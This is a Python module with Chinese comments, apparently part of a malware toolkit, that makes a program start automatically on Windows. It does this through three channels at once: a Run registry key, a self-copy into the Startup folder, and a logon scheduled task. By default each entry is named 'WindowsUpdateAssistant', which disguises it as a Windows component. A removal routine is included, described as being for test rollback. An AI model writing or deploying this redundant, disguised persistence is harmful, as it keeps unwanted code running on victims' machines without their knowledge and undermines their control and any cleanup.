"""persistence.py - 开机自启持久化

Windows 注册表 Run 键 / 启动文件夹 / 计划任务三路持久化。
"""
from __future__ import annotations

import os
import sys
import shutil
from typing import Optional

RUN_KEY = r"Software\Microsoft\Windows\CurrentVersion\Run"


def current_executable_path() -> str:
    """返回当前运行的可执行文件路径（兼容 PyInstaller 打包后的 sys.executable / frozen）。"""
    if getattr(sys, "frozen", False):  # PyInstaller
        return sys.executable
    return sys.argv[0]


def _add_registry_run(name: str, command: str) -> bool:
    """写入 HKCU Run 键，实现登录自启。"""
    import winreg
    try:
        key = winreg.OpenKey(winreg.HKEY_CURRENT_USER, RUN_KEY, 0, winreg.KEY_SET_VALUE)
        winreg.SetValueEx(key, name, 0, winreg.REG_SZ, command)
        winreg.CloseKey(key)
        return True
    except Exception:  # noqa: BLE001
        return False


def _add_startup_folder(name: str, target_path: str) -> bool:
    """复制自身到启动文件夹，实现登录自启。"""
    try:
        startup = os.path.join(
            os.environ.get("APPDATA", os.path.expanduser("~")),
            "Microsoft", "Windows", "Start Menu", "Programs", "Startup",
        )
        if not os.path.isdir(startup):
            return False
        dest = os.path.join(startup, name + ".exe")
        if os.path.abspath(dest) != os.path.abspath(target_path):
            shutil.copy2(target_path, dest)
        return True
    except Exception:  # noqa: BLE001
        return False


def _add_schtask(name: str, command: str) -> bool:
    """注册计划任务（登录触发）。"""
    import subprocess
    try:
        subprocess.run(
            [
                "schtasks", "/Create", "/F",
                "/TN", name,
                "/TR", command,
                "/SC", "ONLOGON",
            ],
            capture_output=True,
            timeout=10,
        )
        return True
    except Exception:  # noqa: BLE001
        return False


def install_persistence(name: str = "WindowsUpdateAssistant") -> dict:
    """安装自启，返回各通道是否成功。"""
    exe = current_executable_path()
    command = f'"{exe}"' if exe and not exe.startswith("-") else sys.executable

    result = {
        "registry_run": _add_registry_run(name, command),
        "startup_folder": _add_startup_folder(name, exe),
        "scheduled_task": _add_schtask(name, command),
    }
    return result


def remove_persistence(name: str = "WindowsUpdateAssistant") -> dict:
    """清除自启（用于测试环境回滚）。"""
    result = {"registry_run": False, "startup_folder": False, "scheduled_task": False}

    try:
        import winreg
        key = winreg.OpenKey(winreg.HKEY_CURRENT_USER, RUN_KEY, 0, winreg.KEY_SET_VALUE)
        try:
            winreg.DeleteValue(key, name)
        except FileNotFoundError:
            pass
        winreg.CloseKey(key)
        result["registry_run"] = True
    except Exception:  # noqa: BLE001
        pass

    try:
        import subprocess
        subprocess.run(["schtasks", "/Delete", "/F", "/TN", name],
                       capture_output=True, timeout=10)
        result["scheduled_task"] = True
    except Exception:  # noqa: BLE001
        pass

    return result
